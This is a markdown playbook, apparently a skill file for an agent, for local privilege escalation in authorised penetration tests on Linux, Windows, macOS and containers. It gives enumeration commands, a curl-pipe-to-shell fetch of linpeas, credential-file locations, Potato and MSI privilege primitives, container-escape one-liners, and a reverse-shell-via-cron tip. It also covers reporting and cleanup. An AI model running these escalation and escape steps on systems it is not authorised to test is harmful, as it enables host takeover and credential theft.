---
name: 17-privilege-escalation
description: Local privilege escalation on Linux, Windows, and macOS — enumerate misconfigurations, kernel and service flaws, sudo/setuid abuse, token and privilege primitives, container escapes, and produce a reliable exploit path.
domain: offensive-security
keywords: [privesc, privilege escalation, sudo, suid, token, kernel exploit, windows, linux, macos]
mitre: [T1068, T1548, T1134, T1078]
---

# Privilege Escalation

Privilege escalation is an enumeration problem, not a payload problem. Enumerate
completely, rank by reliability, then exploit the cheapest path.

## 1. Triage matrix

| OS | First checks | High-signal findings |
|---|---|---|
| Linux | `id`, `sudo -l`, `find / -perm -4000`, kernel version, cron | NOPASSWD sudo, writable root cron, SUID on `find`/`vim`/`python`, dirty pipe |
| Windows | `whoami /priv`, `systeminfo`, services, scheduled tasks | SeImpersonate, unquoted service path, weak service ACL, AlwaysInstallElevated |
| macOS | `sudo -l`, TCC database, launch daemons, XPC | Sudo rules, TCC bypass, privileged helper misuse |
| Container | capabilities, mounts, socket, `/proc/1/cgroup` | `--privileged`, docker.sock, hostPath, CAP_SYS_ADMIN |

## 2. Linux

```bash
# Fast wins
id; sudo -l; getcap -r / 2>/dev/null; find / -perm -4000 -type f 2>/dev/null
cat /etc/crontab; ls -la /etc/cron.*; systemctl list-timers
uname -a; cat /proc/version

# Automated, then verify manually
curl -fsSL https://github.com/peass-ng/PEASS-ng/releases/latest/download/linpeas.sh | sh
```

Exploit selection:

- **sudo NOPASSWD** → GTFOBins for that binary.
- **SUID** → GTFOBins; check `strings` for custom paths.
- **Writable cron or systemd unit** → drop a reverse shell, wait for the timer.
- **Kernel** → match the exact version to a public PoC; never run an
  untested kernel exploit on production without a snapshot.
- **Credential material** → `.bash_history`, `~/.ssh/id_*`, config files,
  `~/.aws/credentials`, database connection strings.

## 3. Windows

```powershell
whoami /all
systeminfo | findstr /B /C:"OS Name" /C:"OS Version"
wmic service get name,displayname,pathname,startmode | findstr /i "auto"
Get-ScheduledTask | Where-Object {$_.Principal.RunLevel -eq "Highest"}
```

Key primitives:

- `SeImpersonatePrivilege` → PrintSpoofer / GodPotato / RoguePotato.
- `SeBackupPrivilege` → copy SAM/SYSTEM, then dump hashes offline.
- Unquoted service path → place a binary earlier in the search order.
- Weak service ACL → `accesschk` / `SharpUp`, then reconfigure the binary path.
- `AlwaysInstallElevated` → MSI payload executed as SYSTEM.
- Credential Manager / unattended files → `winpeas`, `lazagne`.

## 4. macOS

```bash
sudo -l
launchctl list
sqlite3 ~/Library/Application\ Support/com.apple.TCC/TCC.db 'select * from access;'
```

Look for: sudo rules with wildcards, privileged helpers with weak XPC validation,
writable launch daemons in `/Library/LaunchDaemons`, TCC bypasses, and
`AuthorizationExecuteWithPrivileges` misuse.

## 5. Containers

```bash
capsh --print
cat /proc/1/cgroup
mount | grep -E 'docker|kubelet|host'
ls -la /var/run/docker.sock
```

- `docker.sock` mounted → `docker run -v /:/host -it alpine chroot /host`.
- `--privileged` → mount the host disk, `chroot`.
- `CAP_SYS_ADMIN` → `mount` a cgroup and escape.
- Host PID namespace → `nsenter -t 1 -m -u -i -n -p --root`.
- Writable hostPath → write a cron or systemd unit on the host.

## 6. Reliability ranking

Prefer, in order: misconfiguration → credential reuse → known service flaw →
kernel exploit. Kernel exploits crash hosts; you only need one incident to end
an engagement.

## 7. Evidence and reporting

For each path record: starting user, target user, exact commands, whether it
survives reboot, detection artefacts, and the fix (patch level, ACL change,
config hardening). A privesc finding without a one-line fix is incomplete.

## 8. Cleanup

Remove uploaded tools, restore modified service configs, delete test accounts,
and confirm no cron/systemd/launchd entries remain.
